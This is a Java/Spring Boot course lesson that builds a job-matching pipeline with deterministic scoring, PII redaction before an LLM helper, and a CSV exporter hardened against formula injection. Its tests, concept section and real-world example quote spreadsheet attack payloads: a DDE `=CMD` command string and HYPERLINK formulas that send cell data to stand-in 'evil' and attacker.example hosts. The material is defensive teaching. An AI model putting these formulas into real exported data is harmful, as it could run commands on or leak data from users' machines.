# Day 86 — Job Matching Pipeline: Normalized Extraction, Deterministic Scoring, and Formula-Safe CSV

| Field | Value |
| :--- | :--- |
| **Part** | Part VIII — Capstone Projects |
| **Day** | Day 86 of 90 |
| **Duration** | 60–90 minutes |
| **Stack** | `Java 17 \| Spring Boot 3.5.16 \| Maven` |
| **Deliverable** | Complete job-matching pipeline: ingest permitted/mock jobs, normalize titles/skills, deterministic skill extractor + optional LLM helper (redacted input + allowlist validation), weighted `MatchScorer`, result persistence, REST controller, and **CSV formula-injection-safe `SafeCsvExporter`** |
| **Index** | [Course Index](../README.md) |
| **Previous** | [Day 85 — Job-Search Agent: Design](./day-85-job-search-agent-design.md) |
| **Next** | [Day 87 — Enterprise Document Agent](./day-87-enterprise-document-agent.md) |

---

## 1. Concept (Simple English + Hinglish)

On Day 85 we designed the safe domain model and ports. Today we build the **end-to-end Job Matching Pipeline**:
1. **Ingest** permitted/mock jobs via `JobSourceAdapter`.
2. **Normalize** skill aliases (e.g., `"SpringBoot"` -> `"spring boot"`, `"k8s"` -> `"kubernetes"`, `"Postgres"` -> `"postgresql"`).
3. **Extract skills** deterministically using our canonical taxonomy — plus an **optional LLM helper** that receives *only PII-redacted text* and whose output is strictly filtered against an allowlist!
4. **Score deterministically** via `MatchScorer` (no black-box LLM vibes!):
   - Required skills: **50 points**
   - Preferred skills: **20 points**
   - Experience fit: **15 points**
   - Location / remote fit: **15 points**
   - Total: **0.0 – 100.0**
5. **Persist** sorted `MatchResult` records (`PENDING_REVIEW`) and export a **formula-injection-safe CSV**!

**Hinglish intuition:**
Agar tum LLM se poochho *"Score this job out of 100"*, toh aaj 82 dega aur kal 67! Isliye **scoring hamesha deterministic formula (`MatchScorer`) karega** — required skills 50, preferred 20, experience 15, location 15. Aur ek bada security trap dekho: jab CSV Excel/Google Sheets mein khulti hai, agar kisi company name mein `=CMD|' /C calc'!A0` ya `+1+1` ya `@SUM(A1:A2)` likha ho, toh spreadsheet usko **formula ki tarah execute** kar sakti hai! Isliye `SafeCsvExporter` har dangerous prefix (`=`, `+`, `-`, `@`, `\t`, `\r`) ke aage single quote `'` laga deta hai!

### When to Use Deterministic Weighted Scoring — and When NOT to

- **Use** explicit weighted scoring (`MatchScorer`) whenever users need *explainable, repeatable rankings* (`matchedRequiredSkills`, `missingRequiredSkills`).
- **Do NOT** trust unvalidated external job descriptions inside Excel exports — always apply CSV formula neutralization + RFC 4180 quoting.

---

## 2. Internals (Under the Hood)

### CSV Formula Injection Neutralization (OWASP)

When a spreadsheet opens a CSV cell whose first character (even after leading spaces!) is:
- `=` (equals)
- `+` (plus)
- `-` (minus)
- `@` (at-sign)
- `\t` (tab)
- `\r` (carriage return)

Excel / LibreOffice Calc may evaluate it as a formula or DDE command. Our `SafeCsvExporter.neutralize(String value)`:
1. Replaces `null` with `""`.
2. Checks `trimmedStart` (`leading whitespace stripped`) — if non-empty and starts with `=`, `+`, `-`, `@`, or raw string starts with `\t`/`\r`, prefixes a single quote `'`.
3. Wraps in RFC 4180 double quotes `"..."` and escapes internal `"` as `""`.

> Why check *after* stripping leading whitespace? Because payloads like `"   =1+1"` bypass naive `startsWith("=")` checks in some spreadsheet importers!

### Optional LLM Skill Helper Safety

`SkillExtractionService` runs `DeterministicSkillExtractor` FIRST. Only if `optionalLlmExtractor` is enabled/present do we pass **`PrivacyRedactor.redact(resumeText)`** into the LLM, then **discard any skill not present in `SkillNormalizer`'s allowed taxonomy** — preventing hallucinated or prompt-injected skills from inflating scores!

---

## 3. Architecture & Request Flow

```mermaid
flowchart TD
    Req["POST /api/v1/jobs/match"] --> Ingest["JobSourceAdapter.fetchJobs (permitted/mock)"]
    Ingest --> SaveJobs["JobRepository.save"]
    Req --> Redact["PrivacyRedactor (strip email/phone)"]
    Redact --> Extract["DeterministicSkillExtractor + optional LLM helper"]
    Extract --> Norm["SkillNormalizer (aliases -> canonical taxonomy)"]
    SaveJobs --> Scorer["MatchScorer (50 req / 20 pref / 15 exp / 15 loc)"]
    Norm --> Scorer
    Scorer --> SaveMatch["MatchResultRepository (sorted, PENDING_REVIEW)"]
    Export["GET /api/v1/jobs/matches/export.csv"] --> SaveMatch
    Export --> SafeCsv["SafeCsvExporter (RFC 4180 + formula prefix ')"]
```

### Package Tree Diff (Day 86)

```text
src/main/java/com/example/agentic/jobsearch/
├── api/
│   └── JobSearchController.java
├── dto/
│   └── JobMatchRequest.java
└── service/
    ├── DeterministicSkillExtractor.java
    ├── JobMatchingPipelineService.java
    ├── MatchScorer.java
    ├── OptionalLlmSkillHelper.java
    ├── SafeCsvExporter.java
    └── SkillNormalizer.java
```

---

## 4. Dependencies & Configuration

No new external dependencies required (Java `17`, Spring Boot `3.5.16`).

`src/main/resources/application.yml`:

```yaml
jobsearch:
  source-mode: mock-permitted
  auto-apply-enabled: false
  redact-pii-before-llm: true
  weights:
    required-skills: 50.0
    preferred-skills: 20.0
    experience: 15.0
    location: 15.0
```

---

## 5. Complete Runnable Java 17 + Spring Boot Code

### Skill Normalization & Extraction

```java
package com.example.agentic.jobsearch.service;

import org.springframework.stereotype.Component;

import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;

@Component
public class SkillNormalizer {
    private static final Map<String, String> ALIASES = Map.ofEntries(
            Map.entry("java 17", "java"),
            Map.entry("java17", "java"),
            Map.entry("springboot", "spring boot"),
            Map.entry("spring-boot", "spring boot"),
            Map.entry("postgres", "postgresql"),
            Map.entry("psql", "postgresql"),
            Map.entry("k8s", "kubernetes"),
            Map.entry("rest", "rest api"),
            Map.entry("restful api", "rest api"),
            Map.entry("apache kafka", "kafka"),
            Map.entry("reactjs", "react"),
            Map.entry("ts", "typescript"),
            Map.entry("next.js", "nextjs")
    );

    private static final Set<String> CANONICAL_TAXONOMY = Set.of(
            "java", "spring boot", "postgresql", "rest api", "kafka",
            "redis", "docker", "kubernetes", "ollama", "micrometer",
            "react", "typescript", "css", "nextjs", "playwright"
    );

    public String normalize(String raw) {
        if (raw == null || raw.isBlank()) {
            return "";
        }
        String cleaned = raw.trim().toLowerCase(Locale.ROOT).replaceAll("\\s+", " ");
        return ALIASES.getOrDefault(cleaned, cleaned);
    }

    public Set<String> normalizeAll(List<String> skills) {
        Set<String> normalized = new LinkedHashSet<>();
        if (skills == null) {
            return normalized;
        }
        for (String skill : skills) {
            String value = normalize(skill);
            if (!value.isEmpty()) {
                normalized.add(value);
            }
        }
        return normalized;
    }

    public boolean isKnownTaxonomySkill(String canonical) {
        return CANONICAL_TAXONOMY.contains(normalize(canonical));
    }

    public Set<String> taxonomy() {
        return CANONICAL_TAXONOMY;
    }
}
```

```java
package com.example.agentic.jobsearch.service;

import org.springframework.stereotype.Component;

import java.util.LinkedHashSet;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.regex.Pattern;

@Component
public class DeterministicSkillExtractor {
    private static final Map<String, String> TERM_TO_CANONICAL = Map.ofEntries(
            Map.entry("java", "java"),
            Map.entry("spring boot", "spring boot"),
            Map.entry("springboot", "spring boot"),
            Map.entry("postgresql", "postgresql"),
            Map.entry("postgres", "postgresql"),
            Map.entry("rest api", "rest api"),
            Map.entry("kafka", "kafka"),
            Map.entry("redis", "redis"),
            Map.entry("docker", "docker"),
            Map.entry("kubernetes", "kubernetes"),
            Map.entry("k8s", "kubernetes"),
            Map.entry("ollama", "ollama"),
            Map.entry("micrometer", "micrometer"),
            Map.entry("react", "react"),
            Map.entry("typescript", "typescript")
    );

    public Set<String> extract(String redactedText) {
        Set<String> found = new LinkedHashSet<>();
        if (redactedText == null || redactedText.isBlank()) {
            return found;
        }
        String lower = redactedText.toLowerCase(Locale.ROOT);
        for (Map.Entry<String, String> entry : TERM_TO_CANONICAL.entrySet()) {
            String pattern = "\\b" + Pattern.quote(entry.getKey()) + "\\b";
            if (Pattern.compile(pattern).matcher(lower).find()) {
                found.add(entry.getValue());
            }
        }
        return found;
    }
}
```

```java
package com.example.agentic.jobsearch.service;

import java.util.Set;

public interface OptionalLlmSkillHelper {
    Set<String> suggestAdditionalSkills(String redactedText);
}
```

### Deterministic Weighted `MatchScorer`

```java
package com.example.agentic.jobsearch.service;

import com.example.agentic.jobsearch.domain.ApprovalStatus;
import com.example.agentic.jobsearch.domain.Job;
import com.example.agentic.jobsearch.domain.MatchBreakdown;
import com.example.agentic.jobsearch.domain.MatchResult;
import com.example.agentic.jobsearch.domain.ResumeProfile;
import org.springframework.stereotype.Component;

import java.math.BigDecimal;
import java.math.RoundingMode;
import java.time.Instant;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.UUID;

@Component
public class MatchScorer {
    private static final double REQUIRED_WEIGHT = 50.0;
    private static final double PREFERRED_WEIGHT = 20.0;
    private static final double EXPERIENCE_WEIGHT = 15.0;
    private static final double LOCATION_WEIGHT = 15.0;

    private final SkillNormalizer normalizer;

    public MatchScorer(SkillNormalizer normalizer) {
        this.normalizer = normalizer;
    }

    public MatchResult score(ResumeProfile profile, Set<String> candidateSkills, Job job) {
        Set<String> normalizedCandidate = new java.util.LinkedHashSet<>();
        for (String skill : candidateSkills) {
            normalizedCandidate.add(normalizer.normalize(skill));
        }

        Set<String> required = normalizer.normalizeAll(job.requiredSkills());
        Set<String> preferred = normalizer.normalizeAll(job.preferredSkills());

        List<String> matchedReq = new ArrayList<>();
        List<String> missingReq = new ArrayList<>();
        for (String req : required) {
            if (normalizedCandidate.contains(req)) {
                matchedReq.add(req);
            } else {
                missingReq.add(req);
            }
        }

        List<String> matchedPref = new ArrayList<>();
        for (String pref : preferred) {
            if (normalizedCandidate.contains(pref)) {
                matchedPref.add(pref);
            }
        }

        double reqScore = required.isEmpty()
                ? REQUIRED_WEIGHT
                : REQUIRED_WEIGHT * ((double) matchedReq.size() / required.size());

        double prefScore = preferred.isEmpty()
                ? PREFERRED_WEIGHT
                : PREFERRED_WEIGHT * ((double) matchedPref.size() / preferred.size());

        double expScore = scoreExperience(profile.yearsExperience(), job.minYearsExperience());
        double locScore = scoreLocation(profile, job);

        double total = round2(reqScore + prefScore + expScore + locScore);
        MatchBreakdown breakdown = new MatchBreakdown(
                round2(reqScore), round2(prefScore), round2(expScore), round2(locScore),
                matchedReq, missingReq, matchedPref
        );

        return new MatchResult(
                "match-" + UUID.randomUUID().toString().substring(0, 8),
                profile.candidateId(),
                job.id(),
                job.title(),
                job.company(),
                job.location(),
                job.remoteAllowed(),
                total,
                breakdown,
                ApprovalStatus.PENDING_REVIEW,
                false,
                Instant.now()
        );
    }

    private double scoreExperience(int candidateYears, int requiredYears) {
        if (requiredYears == 0 || candidateYears >= requiredYears) {
            return EXPERIENCE_WEIGHT;
        }
        return EXPERIENCE_WEIGHT * ((double) candidateYears / requiredYears);
    }

    private double scoreLocation(ResumeProfile profile, Job job) {
        if (job.remoteAllowed() && profile.openToRemote()) {
            return LOCATION_WEIGHT;
        }
        String jobLoc = job.location().toLowerCase(Locale.ROOT);
        for (String preferred : profile.preferredLocations()) {
            if (jobLoc.equals(preferred.trim().toLowerCase(Locale.ROOT))) {
                return LOCATION_WEIGHT;
            }
        }
        return 0.0;
    }

    private double round2(double value) {
        return BigDecimal.valueOf(value).setScale(2, RoundingMode.HALF_UP).doubleValue();
    }
}
```

### Formula-Injection-Safe CSV Exporter

```java
package com.example.agentic.jobsearch.service;

import com.example.agentic.jobsearch.domain.MatchResult;
import com.example.agentic.jobsearch.port.CsvExporter;
import org.springframework.stereotype.Component;

import java.util.List;

@Component
public class SafeCsvExporter implements CsvExporter {
    private static final String HEADER =
            "jobId,jobTitle,company,location,remoteAllowed,totalScore,matchedRequired,missingRequired,approvalStatus";

    @Override
    public String exportMatches(List<MatchResult> results) {
        StringBuilder sb = new StringBuilder();
        sb.append(HEADER).append("\n");
        for (MatchResult r : results) {
            sb.append(csvCell(r.jobId())).append(',')
                    .append(csvCell(r.jobTitle())).append(',')
                    .append(csvCell(r.company())).append(',')
                    .append(csvCell(r.location())).append(',')
                    .append(csvCell(Boolean.toString(r.remoteAllowed()))).append(',')
                    .append(csvCell(Double.toString(r.totalScore()))).append(',')
                    .append(csvCell(String.join("; ", r.breakdown().matchedRequiredSkills()))).append(',')
                    .append(csvCell(String.join("; ", r.breakdown().missingRequiredSkills()))).append(',')
                    .append(csvCell(r.approvalStatus().name()))
                    .append("\n");
        }
        return sb.toString();
    }

    public String csvCell(String raw) {
        String safe = neutralizeFormula(raw);
        String escaped = safe.replace("\"", "\"\"");
        return "\"" + escaped + "\"";
    }

    public String neutralizeFormula(String raw) {
        if (raw == null || raw.isEmpty()) {
            return "";
        }
        char rawFirst = raw.charAt(0);
        if (rawFirst == '\t' || rawFirst == '\r' || rawFirst == '\n') {
            return "'" + raw;
        }
        String trimmedStart = raw.stripLeading();
        if (!trimmedStart.isEmpty()) {
            char first = trimmedStart.charAt(0);
            if (first == '=' || first == '+' || first == '-' || first == '@') {
                return "'" + raw;
            }
        }
        return raw;
    }
}
```

### Pipeline Service, Request DTO & Controller

```java
package com.example.agentic.jobsearch.dto;

import jakarta.validation.constraints.Min;
import jakarta.validation.constraints.NotBlank;
import jakarta.validation.constraints.Size;

import java.util.List;

public record JobMatchRequest(
        @NotBlank String candidateId,
        @NotBlank @Size(max = 100) String displayName,
        @NotBlank @Size(max = 8000) String resumeText,
        @Min(0) int yearsExperience,
        List<String> preferredLocations,
        boolean openToRemote,
        List<String> declaredSkills,
        @Size(max = 120) String query
) {
}
```

```java
package com.example.agentic.jobsearch.service;

import com.example.agentic.jobsearch.domain.Job;
import com.example.agentic.jobsearch.domain.MatchResult;
import com.example.agentic.jobsearch.domain.ResumeProfile;
import com.example.agentic.jobsearch.domain.Skill;
import com.example.agentic.jobsearch.domain.SkillLevel;
import com.example.agentic.jobsearch.dto.JobMatchRequest;
import com.example.agentic.jobsearch.infrastructure.PrivacyRedactor;
import com.example.agentic.jobsearch.port.CsvExporter;
import com.example.agentic.jobsearch.port.JobRepository;
import com.example.agentic.jobsearch.port.JobSourceAdapter;
import com.example.agentic.jobsearch.port.MatchResultRepository;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.stereotype.Service;

import java.util.ArrayList;
import java.util.Comparator;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Optional;
import java.util.Set;

@Service
public class JobMatchingPipelineService {
    private static final Logger log = LoggerFactory.getLogger(JobMatchingPipelineService.class);

    private final JobSourceAdapter jobSourceAdapter;
    private final JobRepository jobRepository;
    private final MatchResultRepository matchResultRepository;
    private final PrivacyRedactor privacyRedactor;
    private final DeterministicSkillExtractor deterministicExtractor;
    private final SkillNormalizer skillNormalizer;
    private final MatchScorer matchScorer;
    private final CsvExporter csvExporter;
    private final Optional<OptionalLlmSkillHelper> optionalLlmHelper;

    @Autowired
    public JobMatchingPipelineService(
            JobSourceAdapter jobSourceAdapter,
            JobRepository jobRepository,
            MatchResultRepository matchResultRepository,
            PrivacyRedactor privacyRedactor,
            DeterministicSkillExtractor deterministicExtractor,
            SkillNormalizer skillNormalizer,
            MatchScorer matchScorer,
            CsvExporter csvExporter,
            Optional<OptionalLlmSkillHelper> optionalLlmHelper
    ) {
        this.jobSourceAdapter = jobSourceAdapter;
        this.jobRepository = jobRepository;
        this.matchResultRepository = matchResultRepository;
        this.privacyRedactor = privacyRedactor;
        this.deterministicExtractor = deterministicExtractor;
        this.skillNormalizer = skillNormalizer;
        this.matchScorer = matchScorer;
        this.csvExporter = csvExporter;
        this.optionalLlmHelper = optionalLlmHelper;
    }

    public List<MatchResult> runPipeline(JobMatchRequest request) {
        List<Skill> declared = new ArrayList<>();
        if (request.declaredSkills() != null) {
            for (String s : request.declaredSkills()) {
                String normalized = skillNormalizer.normalize(s);
                if (!normalized.isEmpty()) {
                    declared.add(new Skill(normalized, SkillLevel.INTERMEDIATE));
                }
            }
        }

        ResumeProfile profile = new ResumeProfile(
                request.candidateId(),
                request.displayName(),
                request.resumeText(),
                request.yearsExperience(),
                request.preferredLocations(),
                request.openToRemote(),
                declared
        );

        String redactedResume = privacyRedactor.redact(profile.rawResumeText());
        Set<String> candidateSkills = new LinkedHashSet<>(deterministicExtractor.extract(redactedResume));
        for (Skill skill : profile.declaredSkills()) {
            candidateSkills.add(skill.canonicalName());
        }

        if (optionalLlmHelper.isPresent()) {
            try {
                for (String suggested : optionalLlmHelper.get().suggestAdditionalSkills(redactedResume)) {
                    String normalized = skillNormalizer.normalize(suggested);
                    if (skillNormalizer.isKnownTaxonomySkill(normalized)) {
                        candidateSkills.add(normalized);
                    }
                }
            } catch (Exception ex) {
                log.warn("Optional LLM skill helper failed ({}); continuing with deterministic skills only",
                        ex.getClass().getSimpleName());
            }
        }

        List<Job> fetchedJobs = jobSourceAdapter.fetchJobs(request.query());
        matchResultRepository.clearForCandidate(profile.candidateId());

        List<MatchResult> results = new ArrayList<>(fetchedJobs.size());
        for (Job job : fetchedJobs) {
            jobRepository.save(job);
            MatchResult scored = matchScorer.score(profile, candidateSkills, job);
            results.add(matchResultRepository.save(scored));
        }

        results.sort(Comparator.comparingDouble(MatchResult::totalScore).reversed());
        return results;
    }

    public List<MatchResult> getMatches(String candidateId) {
        return matchResultRepository.findByCandidateId(candidateId);
    }

    public String exportMatchesCsv(String candidateId) {
        return csvExporter.exportMatches(matchResultRepository.findByCandidateId(candidateId));
    }
}
```

```java
package com.example.agentic.jobsearch.api;

import com.example.agentic.jobsearch.domain.MatchResult;
import com.example.agentic.jobsearch.dto.JobMatchRequest;
import com.example.agentic.jobsearch.service.JobMatchingPipelineService;
import jakarta.validation.Valid;
import org.springframework.http.HttpHeaders;
import org.springframework.http.MediaType;
import org.springframework.http.ResponseEntity;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.PostMapping;
import org.springframework.web.bind.annotation.RequestBody;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.RestController;

import java.nio.charset.StandardCharsets;
import java.util.List;

@RestController
@RequestMapping("/api/v1/jobs")
public class JobSearchController {
    private final JobMatchingPipelineService pipelineService;

    public JobSearchController(JobMatchingPipelineService pipelineService) {
        this.pipelineService = pipelineService;
    }

    @PostMapping("/match")
    public List<MatchResult> match(@Valid @RequestBody JobMatchRequest request) {
        return pipelineService.runPipeline(request);
    }

    @GetMapping("/matches")
    public List<MatchResult> listMatches(@RequestParam String candidateId) {
        return pipelineService.getMatches(candidateId);
    }

    @GetMapping(value = "/matches/export.csv", produces = "text/csv")
    public ResponseEntity<byte[]> exportCsv(@RequestParam String candidateId) {
        String csv = pipelineService.exportMatchesCsv(candidateId);
        return ResponseEntity.ok()
                .header(HttpHeaders.CONTENT_DISPOSITION, "attachment; filename=\"job-matches.csv\"")
                .contentType(new MediaType("text", "csv", StandardCharsets.UTF_8))
                .body(csv.getBytes(StandardCharsets.UTF_8));
    }
}
```

---

## 6. Windows Commands (Command Prompt & PowerShell)

### Command Prompt (`cmd`)

```bat
mvn test -Dtest=MatchScorerTest,SafeCsvExporterTest,JobMatchingPipelineServiceTest

curl.exe -s -X POST http://localhost:8080/api/v1/jobs/match ^
  -H "Content-Type: application/json" ^
  -d "{\"candidateId\":\"cand-1\",\"displayName\":\"Aarav\",\"resumeText\":\"5 yrs Java 17 SpringBoot Postgres Kafka Docker email aarav@example.org\",\"yearsExperience\":5,\"preferredLocations\":[\"Bengaluru\"],\"openToRemote\":true,\"declaredSkills\":[\"rest api\"],\"query\":\"\"}"

curl.exe -s "http://localhost:8080/api/v1/jobs/matches/export.csv?candidateId=cand-1"
```

### PowerShell

```powershell
mvn test "-Dtest=MatchScorerTest,SafeCsvExporterTest,JobMatchingPipelineServiceTest"
curl.exe -s "http://localhost:8080/api/v1/jobs/matches/export.csv?candidateId=cand-1"
```

---

## 7. Expected Output

```csv
jobId,jobTitle,company,location,remoteAllowed,totalScore,matchedRequired,missingRequired,approvalStatus
"job-101","Senior Java Backend Engineer (AI Platform)","Acme FinTech","Bengaluru","true","93.33","java; spring boot; postgresql; rest api","","PENDING_REVIEW"
"job-102","Java + Kafka Platform Developer","Nimbus Retail","Pune","false","52.5","java; spring boot; kafka","redis","PENDING_REVIEW"
"job-103","Frontend React Engineer","PixelCraft","Mumbai","true","30.0","","react; typescript; css","PENDING_REVIEW"
```

---

## 8. Tests (Scoring, Formula Injection Neutralization, LLM Fallback)

```java
package com.example.agentic.jobsearch.service;

import com.example.agentic.jobsearch.domain.Job;
import com.example.agentic.jobsearch.domain.MatchResult;
import com.example.agentic.jobsearch.domain.ResumeProfile;
import org.junit.jupiter.api.Test;

import java.time.Instant;
import java.util.List;
import java.util.Set;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertTrue;

class MatchScorerTest {
    private final MatchScorer scorer = new MatchScorer(new SkillNormalizer());

    @Test
    void computesDeterministicWeightedScoreAndMissingSkills() {
        ResumeProfile profile = new ResumeProfile(
                "cand-1", "Aarav", "Java Spring Boot Postgres", 4,
                List.of("Bengaluru"), true, List.of()
        );
        Job job = new Job(
                "job-1", "mock", "Java Backend", "Acme", "Bengaluru", true, 4,
                List.of("java", "spring boot", "postgresql", "kafka"),
                List.of("docker", "ollama"),
                "Backend role", "https://example.invalid", true, Instant.now()
        );

        MatchResult result = scorer.score(profile, Set.of("Java 17", "SpringBoot", "Postgres", "docker"), job);

        // Required: 3/4 * 50 = 37.50, Preferred: 1/2 * 20 = 10.00, Exp: 15.00, Loc: 15.00 => 77.50
        assertEquals(77.50, result.totalScore());
        assertEquals(37.50, result.breakdown().requiredSkillScore());
        assertEquals(10.00, result.breakdown().preferredSkillScore());
        assertTrue(result.breakdown().missingRequiredSkills().contains("kafka"));
    }
}
```

```java
package com.example.agentic.jobsearch.service;

import com.example.agentic.jobsearch.domain.ApprovalStatus;
import com.example.agentic.jobsearch.domain.MatchBreakdown;
import com.example.agentic.jobsearch.domain.MatchResult;
import org.junit.jupiter.api.Test;

import java.time.Instant;
import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertTrue;

class SafeCsvExporterTest {
    private final SafeCsvExporter exporter = new SafeCsvExporter();

    @Test
    void neutralizesAllFormulaInjectionPrefixesIncludingLeadingWhitespace() {
        assertEquals("'=CMD|' /C calc'!A0", exporter.neutralizeFormula("=CMD|' /C calc'!A0"));
        assertEquals("'+1+1", exporter.neutralizeFormula("+1+1"));
        assertEquals("'-2+3", exporter.neutralizeFormula("-2+3"));
        assertEquals("'@SUM(A1:A2)", exporter.neutralizeFormula("@SUM(A1:A2)"));
        assertEquals("'  =HYPERLINK(\"http://evil\")", exporter.neutralizeFormula("  =HYPERLINK(\"http://evil\")"));
        assertEquals("'\t=1+1", exporter.neutralizeFormula("\t=1+1"));
    }

    @Test
    void quotesFieldsProperlyAccordingToRfc4180() {
        MatchResult malicious = new MatchResult(
                "m-1", "cand-1", "job-x",
                "=SUM(1,2)", "Acme, \"Evil\" Corp", "Remote", true,
                50.0, new MatchBreakdown(20, 0, 15, 15, List.of(), List.of(), List.of()),
                ApprovalStatus.PENDING_REVIEW, false, Instant.now()
        );
        String csv = exporter.exportMatches(List.of(malicious));
        assertTrue(csv.contains("\"'=SUM(1,2)\""));
        assertTrue(csv.contains("\"Acme, \"\"Evil\"\" Corp\""));
    }
}
```

```java
package com.example.agentic.jobsearch.service;

import com.example.agentic.jobsearch.dto.JobMatchRequest;
import com.example.agentic.jobsearch.infrastructure.InMemoryJobRepository;
import com.example.agentic.jobsearch.infrastructure.InMemoryMatchResultRepository;
import com.example.agentic.jobsearch.infrastructure.MockPermittedJobSourceAdapter;
import com.example.agentic.jobsearch.infrastructure.PrivacyRedactor;
import org.junit.jupiter.api.Test;

import java.util.List;
import java.util.Optional;
import java.util.Set;
import java.util.concurrent.atomic.AtomicReference;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

class JobMatchingPipelineServiceTest {

    @Test
    void redactsPiiBeforeOptionalLlmAndFiltersUnknownSkills() {
        AtomicReference<String> seenByLlm = new AtomicReference<>("");
        OptionalLlmSkillHelper helper = text -> {
            seenByLlm.set(text);
            return Set.of("k8s", "hallucinated-magic-skill");
        };

        SkillNormalizer normalizer = new SkillNormalizer();
        JobMatchingPipelineService pipeline = new JobMatchingPipelineService(
                new MockPermittedJobSourceAdapter(),
                new InMemoryJobRepository(),
                new InMemoryMatchResultRepository(),
                new PrivacyRedactor(),
                new DeterministicSkillExtractor(),
                normalizer,
                new MatchScorer(normalizer),
                new SafeCsvExporter(),
                Optional.of(helper)
        );

        var results = pipeline.runPipeline(new JobMatchRequest(
                "cand-1", "Aarav",
                "Contact aarav@example.org or +91 98765 43210. Java 17 SpringBoot Postgres Kafka.",
                5, List.of("Bengaluru"), true, List.of("rest api"), ""
        ));

        assertFalse(seenByLlm.get().contains("aarav@example.org"));
        assertFalse(seenByLlm.get().contains("98765"));
        assertEquals("job-101", results.get(0).jobId());
        assertTrue(results.get(0).totalScore() > results.get(1).totalScore());
    }
}
```

---

## 9. Common Errors & Debugging

1. **Checking only `raw.startsWith("=")` in CSV export** — Bypassed by `" =1+1"`, `"\t=1+1"`, `"+1+1"`, `"-1+1"`, `"@SUM(A1)"`. Use `neutralizeFormula` on `stripLeading()` AND control chars.
2. **Word boundary regex failing for `C++` or `C#`** — `\b` works well for alphanumeric tokens (`java`, `kafka`, `spring boot`). For symbol-heavy skills like `c++`, use custom whitespace/punctuation boundaries.
3. **LLM helper crashing the entire match job** — Wrap `optionalLlmHelper` in `try/catch` so deterministic matching always finishes.
4. **Hardcoding `Content-Type: text/plain` on CSV downloads** — Set `text/csv; charset=UTF-8` and `Content-Disposition: attachment; filename="job-matches.csv"`.

---

## 10. Production Considerations & Engineering Rules

| Concern | Prototype (Day 86) | Production |
| :--- | :--- | :--- |
| Matching | Weighted keyword taxonomy | Hybrid lexical + pgvector semantic similarity, still scored via transparent weights |
| Persistence | `InMemoryMatchResultRepository` | PostgreSQL with candidate-scoped row access + retention expiry |
| Export | In-memory UTF-8 CSV string | Streaming CSV writer for large datasets + audit log of exports |
| Job feeds | Mock fixture | Scheduled Spring Batch / Kafka consumer over official partner feeds |

**Engineering Rules applied today:**
- **Rule 2:** LLM-suggested skills filtered strictly against `SkillNormalizer` taxonomy allowlist.
- **Rule 7:** External job titles/companies treated as untrusted text and neutralized in CSV exports.
- **Rule 8:** PII redacted before calling `OptionalLlmSkillHelper`.
- **Rule 9:** Pipeline works completely without any LLM configured.

---

## 11. Real-World Example

An attacker publishes a permitted-feed test job whose company name is `=HYPERLINK("http://attacker.example?leak="&A1,"Click")`. When a recruiter exports job matches into Excel, `SafeCsvExporter` prefixes the cell with `'`, rendering literal text instead of executing a spreadsheet formula that could exfiltrate adjacent candidate data!

---

## 12. Daily Study Routine, Assignment & Definition of Done

1. **10 min — Concept:** Verify each weight in `MatchScorer` sums to `100.0`.
2. **10 min — Architecture:** Walk through `PrivacyRedactor -> DeterministicSkillExtractor -> OptionalLlmSkillHelper -> MatchScorer -> SafeCsvExporter`.
3. **30–45 min — Coding:** Implement normalizer, extractor, scorer, CSV exporter, pipeline service, and controller.
4. **10 min — Testing:** Run all three test classes and inspect the exported CSV manually.
5. **5–10 min — Notes:** Note how Excel handles single-quote prefixes in CSV files.

**Assignment:** Add a `GET /api/v1/jobs/matches/{id}/explain` endpoint returning a human-readable explanation of the `MatchBreakdown`.

**Definition of Done:**
- [ ] Pipeline ingests mock/permitted jobs, normalizes skills, scores deterministically, and persists results.
- [ ] Optional LLM helper receives redacted text only and unknown skills are dropped.
- [ ] `SafeCsvExporter` neutralizes `=`, `+`, `-`, `@`, `\t`, `\r` including leading-whitespace variants.
- [ ] All unit tests pass under Java 17 + Spring Boot `3.5.16`.

---

## 13. Interview Questions (5 Crisp Q&As)

1. **What is CSV formula injection and how do you mitigate it in Java?**
   When spreadsheet apps open CSVs containing cells starting with `=`, `+`, `-`, `@`, `\t`, or `\r`, they may evaluate them as formulas or commands. Neutralize by prefixing a single quote `'` (checking after stripping leading whitespace) and RFC 4180 quoting.
2. **Why prefer deterministic weighted scoring over asking an LLM for a `0-100` match score?**
   Deterministic weights are reproducible, cheap, fast, auditable, and explainable (`matchedRequired` vs `missingRequired`). LLMs give noisy, non-reproducible scores.
3. **Why filter optional LLM-extracted skills through a canonical taxonomy allowlist?**
   It prevents hallucinated terms, prompt-injection payloads, or inconsistent synonyms from polluting matching scores.
4. **Why pass `stripLeading()` inside `neutralizeFormula`?**
   Attackers can prepend spaces (`"   =1+1"`) to slip past naive `charAt(0)` checks while some spreadsheet importers still strip spaces and evaluate the formula.
5. **How should the CSV download endpoint handle errors when a candidate has zero matches?**
   Return a valid CSV containing only the header row (`200 OK`) or a clear `404` JSON error depending on API contract — never return a half-written CSV body or stack trace.
